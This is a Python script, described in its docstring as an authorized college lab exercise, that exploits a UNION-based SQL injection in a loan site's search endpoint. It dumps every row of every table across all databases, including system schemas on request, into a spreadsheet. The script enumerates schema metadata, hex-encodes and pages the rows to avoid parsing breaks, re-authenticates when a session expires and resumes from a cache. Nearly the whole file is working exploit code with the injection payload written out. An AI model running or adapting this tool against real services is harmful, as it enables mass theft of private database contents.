#!/usr/bin/env python3
"""FlexiCred s15 - authorized college lab (Task 1: SQL injection).
Author / tester: Sarthi (account: sarthi.darji8). Target: synthetic demo DB.

Dump ALL rows of ALL tables of ALL databases through the UNION injection
point (GET /api/requests/search?q= on https://s15.loan.flexicred.world,
domain only - no IP override) and store the result in ONE .xlsx file:

  * one worksheet per DATABASE (sheet name = shop_s00 ... shop_s17 ...)
  * inside a sheet, every table is stacked: bold title row, bold header
    row (column names + types), then the data rows
  * a leading "_summary" sheet lists database / table / #columns / #rows / status
  * progress is cached to dump_all_cache.json after every table, so a
    re-run skips tables that were already dumped

Rows are transported as HEX(CONCAT_WS(0x1f, ...)) inside a paged
GROUP_CONCAT (LIMIT/OFFSET derived table), so values containing newlines,
separators or quotes can never break the parsing, and group_concat_max_len
can only shorten a page - fetch_all() detects that and retries smaller.

Requires:  pip install openpyxl

Usage:
  python dump_all_xlsx.py                  # all non-system DBs -> flexicred_dump.xlsx
  python dump_all_xlsx.py --all            # also dump mysql/sys/performance_schema/...
  python dump_all_xlsx.py --db shop_s15    # one database only
  python dump_all_xlsx.py --out dump.xlsx --page 6 --delay 0.15
  python dump_all_xlsx.py --quiet           # only print the final consolidated JSON array

Every injected query prints a proper-formatted JSON object -> { "step", "input", "outcome" }:
input = the raw payload + a pasteable URL + HTTP status; outcome = decoded rows / value.
Per table a "table dump result" object carries the row-dump SQL, the column list and the
first decoded row as proof. A consolidated JSON array of all steps is printed at the end
(and with --quiet, only that), ready to paste into the report.
"""
import json, os, sys, urllib.parse

import list_tables_all as L          # reuse login/search/union/one/fetch_all/detect_key

OUT      = "flexicred_dump.xlsx"
CACHE    = "dump_all_cache.json"
PAGE_ROWS = 6                          # rows per request (hex doubles size -> keep small)
MAX_ROWS  = 200000                     # safety cap per table

def columns_of(schema, table):
    """[(name, type), ...] for one table, paged from information_schema."""
    row_expr = "CONCAT_WS(0x7f,column_name,column_type)"
    where = (f"information_schema.columns WHERE table_schema={L.hexs(schema)} "
             f"AND table_name={L.hexs(table)}")
    rows, _total = L.fetch_all(row_expr, where, "ordinal_position", 25,
                               step=f"columns of {schema}.{table}")
    cols = []
    for r in rows:
        p = r.split("\x7f")
        cols.append((p[0], p[1] if len(p) > 1 else "?"))
    return cols

def dump_table(schema, table, col_names):
    """Return (rows_as_field_lists, total_or_None). rows are HEX-decoded."""
    from_clause = f"`{schema}`.`{table}`"
    # re-login once if the session expired mid-run
    cnt = L.one(f"(SELECT COUNT(*) FROM {from_clause})", step=f"row count: {from_clause}")
    if cnt is None and L.LAST["code"] == "401":
        print("  [!] 401 mid-run -> re-login", flush=True)
        L.login()
        cnt = L.one(f"(SELECT COUNT(*) FROM {from_clause})", step=f"row count: {from_clause}")
    if cnt is None:
        return None, None            # e.g. 500 grant denied / 403 WAF -> caller marks error
    inner = "CONCAT_WS(0x1f," + ",".join(
        f"IFNULL(CAST(`{n}` AS CHAR),0x3c4e554c4c3e)" for n in col_names) + ")"   # 0x3c4e554c4c3e = '<NULL>'
    row_expr = f"HEX({inner})"
    packed, total = L.fetch_all(row_expr, from_clause, "1", PAGE_ROWS,
                                step=f"dump rows: {from_clause}")
    rows = []
    for hx in packed:
        try:
            line = bytes.fromhex(hx).decode("utf-8", "replace")
        except Exception:
            continue
        fields = [None if f == "<NULL>" else f for f in line.split("\x1f")]
        rows.append(fields)
    # JSON evidence: one input->outcome object per table (decoded first row as proof)
    L.jrec(f"table dump result: {schema}.{table}",
           {"table": f"{schema}.{table}", "columns": list(col_names),
            "row_dump_sql": (f"' UNION SELECT 1,2,(SELECT GROUP_CONCAT(HEX(CONCAT_WS(0x1f,...)) "
                             f"SEPARATOR 0x0a) FROM (SELECT * FROM {from_clause} "
                             f"ORDER BY 1 LIMIT {PAGE_ROWS} OFFSET <n>) _p),4,5,6-- -")},
           {"rows_returned": len(rows), "reported_total": total,
            "first_row": dict(zip(col_names, rows[0])) if rows else None})
    return rows, total

def conv(v):
    """Best-effort Excel-friendly value: keep text, but make numbers numeric."""
    if v is None:
        return None
    try: return int(v)
    except Exception: pass
    try: return float(v)
    except Exception: pass
    return v

def safe_sheet(name):
    for ch in ':\\/?*[]':
        name = name.replace(ch, "_")
    return name[:31]

def main(argv=None):
    global OUT, CACHE, PAGE_ROWS
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")  # Windows cp1252 console safety
    except Exception:
        pass
    args = sys.argv[1:] if argv is None else argv
    include_system = "--all" in args
    only_db = args[args.index("--db")+1] if "--db" in args else None
    if "--out" in args:   OUT = args[args.index("--out")+1]
    if "--cache" in args: CACHE = args[args.index("--cache")+1]
    if "--page" in args:  PAGE_ROWS = int(args[args.index("--page")+1])
    if "--delay" in args: L.DELAY = float(args[args.index("--delay")+1])
    if "--quiet" in args: L.LOG = False   # don't print every [Q]/[URL]/[R] query log

    try:
        from openpyxl import Workbook
        from openpyxl.styles import Font
    except ImportError:
        print("openpyxl is required:  pip install openpyxl"); sys.exit(1)
    bold = Font(bold=True)

    L.login()
    k = L.detect_key()
    print(f"=== Full DB dump -> xlsx - tester: Sarthi ({L.USER}) ===")
    print(f"target https://{L.H} | output column key = '{k}' | page={PAGE_ROWS} rows/req | delay={L.DELAY}s")
    print(f"  version = {L.one('@@version')} | db user = {L.one('CURRENT_USER')} | host = {L.one('@@hostname')}\n")

    tables, total = L.list_all_tables(include_system, only_db)
    jobs = [(s, t) for s in sorted(tables) for t in sorted(tables[s])]
    print(f"{total} table(s) across {len(tables)} database(s) to dump\n")

    cache = {}
    if os.path.exists(CACHE):
        try: cache = json.load(open(CACHE, encoding="utf-8"))
        except Exception: cache = {}

    wb = Workbook()
    summary = wb.active
    summary.title = "_summary"
    summary.append(["database", "table", "columns", "rows", "status"])
    for c in summary[1]: c.font = bold
    sheets = {}

    for i, (s, t) in enumerate(jobs, 1):
        key = f"{s}.{t}"
        if key in cache:
            entry = cache[key]
            print(f"[{i}/{len(jobs)}] {key}: cached ({len(entry['rows'])} rows)", flush=True)
        else:
            print(f"[{i}/{len(jobs)}] {key}: fetching columns...", flush=True)
            cols = columns_of(s, t)
            if not cols:
                cache[key] = {"columns": [], "rows": [], "status": "no-columns"}
                json.dump(cache, open(CACHE, "w", encoding="utf-8"), ensure_ascii=False)
                summary.append([s, t, 0, 0, "no-columns"])
                continue
            names = [c for c, _ in cols]
            rows, tot = dump_table(s, t, names)
            if rows is None:
                status = f"error(http {L.LAST['code'] or '?'})"
                cache[key] = {"columns": [[n, ty] for n, ty in cols], "rows": [], "status": status}
                print(f"    !! {status} - skipped", flush=True)
            else:
                if tot is not None and int(tot) > MAX_ROWS:
                    status = f"skipped(> {MAX_ROWS} rows)"
                    rows = []
                else:
                    status = "ok"
                cache[key] = {"columns": [[n, ty] for n, ty in cols], "rows": rows, "status": status}
                print(f"    {len(rows)} rows ({status})", flush=True)
            json.dump(cache, open(CACHE, "w", encoding="utf-8"), ensure_ascii=False)   # save after every table
            entry = cache[key]

        # write into the per-database sheet
        if s not in sheets:
            sheets[s] = wb.create_sheet(title=safe_sheet(s))
        ws = sheets[s]
        cols = [tuple(c) for c in entry["columns"]]
        r = ws.max_row + 2 if ws.max_row > 1 else 1
        ws.cell(r, 1, f"TABLE {key}  ({len(entry['rows'])} rows)  [{entry['status']}]").font = bold
        r += 1
        for j, (cname, ctype) in enumerate(cols, 1):
            ws.cell(r, j, f"{cname} {ctype}").font = bold
        r += 1
        for fields in entry["rows"]:
            for j, v in enumerate(fields, 1):
                ws.cell(r, j, conv(v))
            r += 1
        summary.append([s, t, len(cols), len(entry["rows"]), entry["status"]])

    wb.save(OUT)
    n_ok = sum(1 for v in cache.values() if v["status"] == "ok")
    print(f"\nSaved -> {OUT}  ({len(sheets)} database sheets + _summary, {n_ok} tables dumped ok)")
    print(f"Cache -> {CACHE}  (re-run to resume)   (tester: Sarthi)")

    L.dump_json_log("dump_all_xlsx query log")   # consolidated input->outcome array for the doc

if __name__ == "__main__":
    main()
